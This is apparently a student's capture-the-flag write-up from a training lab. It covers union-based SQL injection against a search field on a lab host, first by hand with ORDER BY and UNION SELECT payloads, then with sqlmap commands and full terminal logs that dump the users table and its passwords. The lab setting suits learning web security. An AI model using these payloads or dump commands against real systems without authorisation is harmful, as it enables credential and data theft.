HackSmarter – Chapter 11.10
Challenge: SQL Injection (Manual)

Target
10.1.24.223

Vulnerability
Union-Based SQL Injection in the "Search Products" functionality.

Objective
Dump usernames and passwords from the backend database and retrieve the admin password (flag).


------------------------------------------------
1. Identify SQL Injection
------------------------------------------------

Test payload:

' ORDER BY 1 --

Page loads normally → query executes → SQL injection confirmed.


------------------------------------------------
2. Determine Number of Columns
------------------------------------------------

Test sequential ORDER BY payloads:

' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --
' ORDER BY 4 --
' ORDER BY 5 --
' ORDER BY 6 --

Result:

ORDER BY 1 → works  
ORDER BY 2 → works  
ORDER BY 3 → works  
ORDER BY 4 → works  
ORDER BY 5 → works  
ORDER BY 6 → error  

Error message:

SQL Error: 1st ORDER BY term out of range - should be between 1 and 5

Conclusion:

Number of columns = 5


------------------------------------------------
3. Identify Visible Columns
------------------------------------------------

Test payload:

' UNION SELECT 'AAA','BBB','CCC','DDD','EEE' --

Observed output on page:

BBB
CCC
$DDD

Interpretation:

Column 2 → product title
Column 3 → description
Column 4 → price field


------------------------------------------------
4. Dump Database Credentials
------------------------------------------------

Use visible columns to display database fields.

Payload:

' UNION SELECT NULL,username,password,'0',NULL FROM users --

Result displayed on page:

admin
Flag{SQLi_Is_Fun_And_Dangerous}


------------------------------------------------
5. Final Flag
------------------------------------------------

Flag{SQLi_Is_Fun_And_Dangerous}


------------------------------------------------
Key Concepts Practiced
------------------------------------------------

Union-Based SQL Injection
Column enumeration using ORDER BY
Identifying visible columns
Extracting database data with UNION SELECT
Manual SQL injection exploitation


------------------------------------------------
Pentesting Workflow Applied
------------------------------------------------

Recon
↓
Identify input field
↓
Test SQL syntax break
↓
Enumerate columns
↓
Identify visible output columns
↓
Use UNION SELECT to extract data
↓
Capture flag and document findings







HackSmarter – SQL Injection with SQLMap

Target:
10.1.24.223

Vulnerable parameter:
search (GET)

Initial detection command:
sqlmap -u "http://10.1.24.223/?search=test" --batch --dbs

Key findings:
- Parameter 'search' is injectable
- Injection type: UNION query
- Column count: 5
- Back-end DBMS: SQLite

Enumerate tables:
sqlmap -u "http://10.1.24.223/?search=test" --batch --tables

Tables found:
- products
- users

Dump users table:
sqlmap -u "http://10.1.24.223/?search=test" --batch -T users --dump

Dumped data:
| id | is_admin | password                        | username |
| 1  | 1        | Flag{SQLi_Is_Fun_And_Dangerous} | admin    |
| 2  | 0        | guest123                        | guest    |

CSV output:
~/.local/share/sqlmap/output/10.1.24.223/dump/SQLite_masterdb/users.csv

Lab question:
I was able to dump the database with SQLMap!

Correct answer:
Yes!


Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Users\tmlyz> wsl -d kali-linux
┌──(tmlyz㉿DESKTOP-45V4MCO)-[/mnt/c/Users/tmlyz]
└─$ cd ~

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ ping -c 2 10.1.24.223
PING 10.1.24.223 (10.1.24.223) 56(84) bytes of data.
64 bytes from 10.1.24.223: icmp_seq=1 ttl=62 time=14.5 ms
64 bytes from 10.1.24.223: icmp_seq=2 ttl=62 time=220 ms

--- 10.1.24.223 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 14.463/117.122/219.782/102.659 ms

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ ping -c 2 10.1.24.223
PING 10.1.24.223 (10.1.24.223) 56(84) bytes of data.
64 bytes from 10.1.24.223: icmp_seq=1 ttl=62 time=103 ms
64 bytes from 10.1.24.223: icmp_seq=2 ttl=62 time=141 ms

--- 10.1.24.223 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 102.783/122.015/141.248/19.232 ms

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ ip -a br
Object "br" is unknown, try "ip help".

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ ip -br a 10.1.24.223
Command "10.1.24.223" is unknown, try "ip address help".

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ ip -br a
lo               UNKNOWN        127.0.0.1/8 10.255.255.254/32 ::1/128
eth0             UP             172.23.143.138/20 fe80::215:5dff:fee9:3cc6/64
tun0             UNKNOWN        10.200.36.146/16 fe80::c823:c565:3f4d:2096/64

┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ sqlmap -u "http://10.1.24.223/?search=test" --batch --dbs
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.9.11#stable}
|_ -| . [.]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 05:09:31 /2026-03-12/

[05:09:31] [INFO] testing connection to the target URL
[05:09:31] [INFO] checking if the target is protected by some kind of WAF/IPS
[05:09:31] [INFO] testing if the target URL content is stable
[05:09:32] [INFO] target URL content is stable
[05:09:32] [INFO] testing if GET parameter 'search' is dynamic
[05:09:32] [WARNING] GET parameter 'search' does not appear to be dynamic
[05:09:32] [INFO] heuristic (basic) test shows that GET parameter 'search' might be injectable
[05:09:32] [INFO] testing for SQL injection on GET parameter 'search'
[05:09:32] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[05:09:32] [WARNING] reflective value(s) found and filtering out
[05:09:32] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[05:09:32] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[05:09:33] [INFO] testing 'PostgreSQL AND error-based - WHERE or HAVING clause'
[05:09:33] [INFO] testing 'Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)'
[05:09:33] [INFO] testing 'Oracle AND error-based - WHERE or HAVING clause (XMLType)'
[05:09:33] [INFO] testing 'Generic inline queries'
[05:09:33] [INFO] testing 'PostgreSQL > 8.1 stacked queries (comment)'
[05:09:33] [INFO] testing 'Microsoft SQL Server/Sybase stacked queries (comment)'
[05:09:33] [INFO] testing 'Oracle stacked queries (DBMS_PIPE.RECEIVE_MESSAGE - comment)'
[05:09:34] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[05:09:34] [INFO] testing 'PostgreSQL > 8.1 AND time-based blind'
[05:09:34] [INFO] testing 'Microsoft SQL Server/Sybase time-based blind (IF)'
[05:09:34] [INFO] testing 'Oracle AND time-based blind'
it is recommended to perform only basic UNION tests if there is not at least one other (potential) technique found. Do you want to reduce the number of requests? [Y/n] Y
[05:09:34] [INFO] testing 'Generic UNION query (NULL) - 1 to 10 columns'
[05:09:34] [WARNING] using unescaped version of the test because of zero knowledge of the back-end DBMS. You can try to explicitly set it with option '--dbms'
[05:09:35] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[05:09:35] [INFO] target URL appears to have 5 columns in query
[05:09:35] [WARNING] applying generic concatenation (CONCAT)
[05:09:35] [INFO] GET parameter 'search' is 'Generic UNION query (NULL) - 1 to 10 columns' injectable
[05:09:35] [INFO] checking if the injection point on GET parameter 'search' is a false positive
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 82 HTTP(s) requests:
---
Parameter: search (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: search=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(CONCAT('qqbpq','TXlGLuAWDcYABuxzknMYtCBPmSJaCdBnUyvEfwKb'),'qkkqq'),NULL-- mIjg
---
[05:09:35] [INFO] testing MySQL
[05:09:35] [WARNING] the back-end DBMS is not MySQL
[05:09:35] [INFO] testing Oracle
[05:09:35] [WARNING] the back-end DBMS is not Oracle
[05:09:35] [INFO] testing PostgreSQL
[05:09:36] [WARNING] the back-end DBMS is not PostgreSQL
[05:09:36] [INFO] testing Microsoft SQL Server
[05:09:36] [WARNING] the back-end DBMS is not Microsoft SQL Server
[05:09:36] [INFO] testing SQLite
[05:09:36] [INFO] confirming SQLite
[05:09:36] [INFO] actively fingerprinting SQLite
[05:09:36] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[05:09:36] [WARNING] on SQLite it is not possible to enumerate databases (use only '--tables')
[05:09:36] [INFO] fetched data logged to text files under '/home/tmlyz/.local/share/sqlmap/output/10.1.24.223'

[*] ending @ 05:09:36 /2026-03-12/


┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ sqlmap -u "http://10.1.24.223/?search=test" --batch --tables
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.9.11#stable}
|_ -| . [.]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 05:11:09 /2026-03-12/

[05:11:10] [INFO] resuming back-end DBMS 'sqlite'
[05:11:10] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: search=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(CONCAT('qqbpq','TXlGLuAWDcYABuxzknMYtCBPmSJaCdBnUyvEfwKb'),'qkkqq'),NULL-- mIjg
---
[05:11:10] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[05:11:10] [INFO] fetching tables for database: 'SQLite_masterdb'
[05:11:10] [WARNING] reflective value(s) found and filtering out
<current>
[2 tables]
+----------+
| products |
| users    |
+----------+

[05:11:10] [INFO] fetched data logged to text files under '/home/tmlyz/.local/share/sqlmap/output/10.1.24.223'

[*] ending @ 05:11:10 /2026-03-12/


┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$ sqlmap -u "http://10.1.24.223/?search=test" --batch -T users --dump
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.9.11#stable}
|_ -| . [)]     | .'| . |
|___|_  [,]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 05:12:54 /2026-03-12/

[05:12:54] [INFO] resuming back-end DBMS 'sqlite'
[05:12:54] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: search=test' UNION ALL SELECT NULL,NULL,NULL,CONCAT(CONCAT('qqbpq','TXlGLuAWDcYABuxzknMYtCBPmSJaCdBnUyvEfwKb'),'qkkqq'),NULL-- mIjg
---
[05:12:54] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[05:12:54] [INFO] fetching columns for table 'users'
[05:12:55] [WARNING] reflective value(s) found and filtering out
[05:12:55] [INFO] fetching entries for table 'users'
Database: <current>
Table: users
[2 entries]
+----+----------+---------------------------------+----------+
| id | is_admin | password                        | username |
+----+----------+---------------------------------+----------+
| 1  | 1        | Flag{SQLi_Is_Fun_And_Dangerous} | admin    |
| 2  | 0        | guest123                        | guest    |
+----+----------+---------------------------------+----------+

[05:12:55] [INFO] table 'SQLite_masterdb.users' dumped to CSV file '/home/tmlyz/.local/share/sqlmap/output/10.1.24.223/dump/SQLite_masterdb/users.csv'
[05:12:55] [INFO] fetched data logged to text files under '/home/tmlyz/.local/share/sqlmap/output/10.1.24.223'

[*] ending @ 05:12:55 /2026-03-12/


┌──(tmlyz㉿DESKTOP-45V4MCO)-[~]
└─$



